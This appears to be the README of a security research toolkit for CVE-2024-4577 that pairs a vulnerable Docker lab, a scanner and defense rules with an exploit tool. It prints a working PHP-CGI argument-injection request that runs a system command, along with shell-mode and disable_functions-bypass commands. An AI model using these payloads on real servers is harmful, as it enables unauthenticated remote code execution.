# PHP2Shell

<p align="center">
  <img src="https://img.shields.io/badge/CVE-2024--4577-red?style=for-the-badge" alt="CVE-2024-4577">
  <img src="https://img.shields.io/badge/CVSS-9.8%20Critical-darkred?style=for-the-badge" alt="CVSS 9.8">
  <img src="https://img.shields.io/badge/Python-3.10+-blue?style=for-the-badge&logo=python&logoColor=white" alt="Python 3.10+">
  <img src="https://img.shields.io/badge/Docker-Lab-2496ED?style=for-the-badge&logo=docker&logoColor=white" alt="Docker">
  <img src="https://img.shields.io/badge/License-MIT-green?style=for-the-badge" alt="MIT License">
</p>

<p align="center">
  <b>A comprehensive security research toolkit for analyzing, exploiting, detecting, and defending against CVE-2024-4577 (PHP CGI Argument Injection).</b>
</p>

---

## Offline Detection Demo

Run the demo and evaluate both detection cases after installing PHP2Shell.

```bash
php2shell analyze-log --demo
php2shell evaluate
```

One of the demo findings flags a successful HTTP response on a sensitive path.

```text
line 3 [config-file-probe] 200 GET /.env possible-exposure: Sensitive configuration path: /.env
```

On the nine labeled synthetic requests supplied with the package, grouping overlapping signals reduced false positives from one to zero for the CVE case.

| Detection case | TP | FP | FN | TN | Precision | Recall |
|----------------|---:|---:|---:|---:|----------:|-------:|
| CVE-2024-4577 with original IOC count | 2 | 1 | 0 | 6 | 0.667 | 1.000 |
| CVE-2024-4577 with grouped indicators | 2 | 0 | 0 | 7 | 1.000 | 1.000 |
| Config file probe | 2 | 0 | 0 | 7 | 1.000 | 1.000 |

## Overview

**CVE-2024-4577** is a critical (CVSS 9.8) vulnerability in PHP running in CGI mode on Windows. Discovered by [Orange Tsai](https://devco.re/) of DEVCORE in June 2024, it exploits Windows' "Best-Fit" character mapping to bypass the 12-year-old fix for CVE-2012-1823, achieving **unauthenticated Remote Code Execution**.

This toolkit covers the **full vulnerability lifecycle**:

| Component | Purpose |
|-----------|---------|
| **Lab** | Docker-based vulnerable environment with A/B comparison |
| **Exploit** | Multi-mode exploitation tool with payload selection |
| **Scanner** | 4-stage vulnerability detection pipeline |
| **Defense** | WAF rules, IDS signatures, YARA/Sigma rules, log analyzer |

> **Disclaimer**: This tool is for **authorized security testing and education only**. See [DISCLAIMER.md](DISCLAIMER.md).

## Quick Start

```bash
# Install
git clone https://github.com/YOUR_USERNAME/php2shell.git
cd php2shell
pip install -e .

# Start the vulnerable lab
make lab-up

# Check if target is vulnerable
php2shell exploit http://localhost:8080/hello.php --mode check

# Execute a command
php2shell exploit http://localhost:8080/hello.php --mode exec -c "id"

# Interactive shell
php2shell exploit http://localhost:8080/hello.php --mode shell
```

## How It Works

<p align="center">
  <img src="docs/images/cve-2024-4577-flow.svg" alt="Exploit flow: an attacker sends POST (%AD) to Apache, the CGI wrapper maps %AD to %2D, php-cgi interprets CLI arguments, and PHP executes the POST body, producing RCE output." width="100%">
</p>

**The Core Bypass:**
- PHP's CVE-2012-1823 fix blocks `-` (0x2D) in CGI query strings
- Windows Best-Fit mapping converts soft hyphen `0xAD` → `0x2D`
- Attacker sends `%AD` instead of `%2D` → bypasses the filter → CLI flag injection → RCE

## Lab Environment

The Docker lab provides two containers for A/B comparison:

| Container | Port | PHP Version | Status |
|-----------|------|-------------|--------|
| `vulnerable` | 8080 | PHP 8.1.28 | Vulnerable |
| `patched` | 8081 | PHP 8.3.8 | Patched |

A custom CGI wrapper script simulates Windows Best-Fit character mapping on Linux, making the lab reproducible on any platform.

```bash
# Start lab
make lab-up

# Verify lab is working
make lab-verify

# Stop lab
make lab-down
```

### Manual Verification

```bash
# This should return command output (vulnerable):
curl -s -X POST \
  "http://localhost:8080/hello.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
  -d "<?php system('id'); ?>"

# This should NOT work (patched):
curl -s -X POST \
  "http://localhost:8081/hello.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" \
  -d "<?php system('id'); ?>"
```

## Exploit Tool

### Modes

| Mode | Description |
|------|-------------|
| `check` | Non-destructive vulnerability check |
| `exec` | Execute a single command |
| `shell` | Interactive pseudo-shell |
| `upload` | Upload content to target |
| `info` | Gather system information |

### Payload Types

```bash
# Default (system)
php2shell exploit http://target/index.php -m exec -c "whoami"

# Alternative PHP functions (bypass disable_functions)
php2shell exploit http://target/index.php -m exec -c "whoami" -p passthru
php2shell exploit http://target/index.php -m exec -c "whoami" -p shell_exec
php2shell exploit http://target/index.php -m exec -c "whoami" -p proc_open
php2shell exploit http://target/index.php -m exec -c "whoami" -p popen
php2shell exploit http://target/index.php -m exec -c "whoami" -p exec
```

### Proxy Support (Burp Suite / ZAP)

```bash
php2shell exploit http://target/index.php -m exec -c "id" --proxy http://127.0.0.1:8080
```

## Scanner

4-stage detection pipeline with configurable depth:

1. **Fingerprint** — PHP version extraction from headers
2. **CGI Detection** — Identify CGI mode vs FPM/mod_php
3. **Best-Fit Probe** — Test for character mapping bypass
4. **Confirmation** — Active exploit verification (opt-in)

```bash
# Scan single target
php2shell scan http://target/index.php

# Scan multiple targets
php2shell scan http://target1/ http://target2/ http://target3/

# Scan from file with active confirmation
php2shell scan -f targets.txt --confirm

# Output formats
php2shell scan http://target/ --format json -o results.json
php2shell scan http://target/ --format html -o report.html
```

## Defense Toolkit

Generate defense artifacts for your security infrastructure:

```bash
# Generate all defense rules
php2shell defend --type all -o ./defense-rules/

# Generate specific rule types
php2shell defend --type modsecurity -o ./waf/
php2shell defend --type snort -o ./ids/
php2shell defend --type suricata -o ./ids/
```

### Included Rules

| Format | File | Use Case |
|--------|------|----------|
| ModSecurity | `cve-2024-4577.conf` | Web Application Firewall |
| Snort 3 | `cve-2024-4577.rules` | Network IDS |
| Suricata | `cve-2024-4577.rules` | Network IDS |
| YARA | `cve-2024-4577.yar` | File/traffic analysis |
| Sigma | `cve-2024-4577.yml` | SIEM integration |

### Log Analysis

```python
from php2shell.defense.log_analyzer import LogAnalyzer

analyzer = LogAnalyzer()
results = analyzer.analyze_file("/var/log/apache2/access.log")
analyzer.print_results(results)
```

JSONL output goes to stdout, while malformed-line counts go to stderr.

```bash
php2shell analyze-log --demo --format jsonl
php2shell analyze-log /var/log/apache2/access.log --case cve-2024-4577
php2shell analyze-log /var/log/apache2/access.log --case config-file-probe --format jsonl
php2shell evaluate --format json
```

The Apache Combined log parser feeds two cases. `cve-2024-4577` requires at least two distinct indicators, with `%C0%AD` counted once as an overlapping Best-Fit signal. `config-file-probe` checks exact `/.env` and `/.git/config` paths after query removal and one URL-decoding pass. A `2xx` response is labeled as a possible exposure. Other response codes indicate a probe.

## Technical Deep-Dive

| Document | Description |
|----------|-------------|
| [Technical Analysis](docs/TECHNICAL_ANALYSIS.md) | Root cause, exploit chain, patch analysis |
| [Best-Fit Mapping](docs/BEST_FIT_MAPPING.md) | Windows character mapping internals |
| [CVE Timeline](docs/CVE_TIMELINE.md) | From CVE-2012-1823 to mass exploitation |
| [Detection Guide](docs/DETECTION_GUIDE.md) | Blue team playbook |

## Project Structure

```
php2shell/
├── src/php2shell/          # Python package
│   ├── core/               # Exploit engine (encoder, payloads, transport)
│   ├── scanner/            # Vulnerability scanner (fingerprint, detector)
│   ├── defense/            # Defense generators, log detection, and evaluation
│   ├── utils/              # Shared utilities
│   └── cli.py              # Click CLI interface
├── lab/                    # Docker lab environment
│   ├── Dockerfile.*        # Vulnerable and patched PHP builds
│   └── apache/             # Apache + Best-Fit CGI wrapper
├── defense/                # Static defense rule files
├── docs/                   # Technical documentation
├── tests/                  # Unit and integration tests
└── examples/               # Usage examples
```

## Development

```bash
# Install with dev dependencies
pip install -e ".[dev]"

# Run tests
make test

# Run integration tests (requires Docker lab)
make lab-up && make test-integration

# Lint
make lint

# Format
make format
```

## References

- [DEVCORE Security Alert](https://devco.re/blog/2024/06/06/security-alert-cve-2024-4577-php-cgi-argument-injection-vulnerability-en/) — Original advisory
- [watchTowr Labs Analysis](https://labs.watchtowr.com/no-way-php-strikes-again-cve-2024-4577/) — Technical breakdown
- [NIST NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-4577) — CVE entry
- [PHP Changelog](https://www.php.net/ChangeLog-8.php) — Patch details
- [CISA KEV](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) — Known exploited vulnerability

## License

This project is licensed under the MIT License. See [LICENSE](LICENSE) for details.

**This tool is for authorized security testing and educational purposes only.** See [DISCLAIMER.md](DISCLAIMER.md).
